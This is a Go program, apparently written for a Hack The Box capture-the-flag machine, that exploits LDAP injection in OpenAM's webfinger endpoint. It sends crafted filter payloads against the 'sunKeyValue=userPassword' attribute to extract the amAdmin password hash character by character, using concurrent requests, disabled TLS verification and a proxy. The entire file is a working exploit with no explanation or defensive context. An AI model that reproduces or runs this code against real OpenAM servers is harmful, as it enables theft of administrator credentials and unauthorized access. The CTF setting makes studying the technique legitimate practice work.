package main

import (
	"container/ring"
	"crypto/tls"
	"fmt"
	"math/rand"
	"net/http"
	"net/url"
	"sync"
	"time"
)

func main() {
	baseURL := "https://sso.management.htb/openam/"
	proxy := "http://localhost:8080/"
	user := "amAdmin"
	rateLimit := 6

	payloadUsername := fmt.Sprintf(".well-known/webfinger?resource=http://x/%s)", user)
	partURL := fmt.Sprintf("%s%s", baseURL, payloadUsername)

	testCharPayload := "(sunKeyValue=userPassword=%s*)(%%2526&rel=http://openid.net/specs/connect/1.0/issuer"
	testCrackedPayload := "(sunKeyValue=userPassword=%s)(%%2526&rel=http://openid.net/specs/connect/1.0/issuer"

	dict := makeRing()
	password := ""

	tlsConfig := &tls.Config{
		InsecureSkipVerify: true,
	}

	var transport *http.Transport

	if proxy != "" {
		proxyURL, _ := url.Parse(proxy)
		transport = &http.Transport{
			Proxy:           http.ProxyURL(proxyURL),
			TLSClientConfig: tlsConfig,
		}
	} else {
		transport = &http.Transport{
			TLSClientConfig: tlsConfig,
		}
	}

	client := &http.Client{
		Transport: transport,
		Timeout:   30 * time.Second,
	}

	cracked := make(chan string, 1)
	foundChar := make(chan string, 1)

	wg := &sync.WaitGroup{}
	wg.Add(1)

	printHeader()

loop:
	for {
		select {
		case <-cracked:
			fmt.Printf("\n[+] Cracked! Password hash is: \"%s\"\n", password)
			wg.Done()
			break loop

		case char := <-foundChar:
			password += char
			fmt.Printf("[+] Progress: '%s'\n", password)

			go func(password string) {
				time.Sleep(time.Duration(rand.Intn(3)+3) * time.Microsecond)
				time.Sleep(1 * time.Second)
				checkCracked(client, &partURL, &testCharPayload, &password, &cracked)
			}(password)

		default:
			for i := 0; i < rateLimit-1; i++ {
				testChar := dict.Value.(string)
				go func(password, testChar string) {
					time.Sleep(time.Duration(rand.Intn(3)+3) * time.Microsecond)
					time.Sleep(1 * time.Second)
					getChar(client, &partURL, &testCrackedPayload, &password, &testChar, &foundChar)
				}(password, testChar)
				dict = dict.Next()
			}

			time.Sleep(1 * time.Second)
		}
	}

	wg.Wait()
}

func checkCracked(client *http.Client, targetURL, payload, password *string, cracked *chan string) {
	fullPayload := fmt.Sprintf(*payload, url.QueryEscape(*password))
	fullURL := fmt.Sprintf("%s%s", *targetURL, fullPayload)

	req, err := http.NewRequest("GET", fullURL, nil)
	if err != nil {
		return
	}

	res, err := client.Do(req)
	if err != nil {
		return
	}
	defer res.Body.Close()

	if res.StatusCode == 200 {
		*cracked <- *password
	}
}

func getChar(client *http.Client, targetURL, payload, password, testChar *string, foundChar *chan string) {
	combinedPass := url.QueryEscape(fmt.Sprintf("%s%s", *password, *testChar))
	fullPayload := fmt.Sprintf(*payload, combinedPass)
	fullURL := fmt.Sprintf("%s%s", *targetURL, fullPayload)

	req, err := http.NewRequest("GET", fullURL, nil)
	if err != nil {
		return
	}

	res, err := client.Do(req)
	if err != nil {
		return
	}
	defer res.Body.Close()

	if res.StatusCode == 200 {
		*foundChar <- *testChar
	}
}

func makeRing() *ring.Ring {
	dictionary := "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz1234567890$+/.="

	buf := ring.New(len(dictionary))
	for _, c := range dictionary {
		buf.Value = string(c)
		buf = buf.Next()
	}

	return buf
}

func printHeader() {
	fmt.Println("")
	fmt.Println("============================================")
	fmt.Println("    OpenAM LDAP Injection Exploit")
	fmt.Println("         [SSL/TLS Enabled]")
	fmt.Println("============================================")
	fmt.Println("")
}


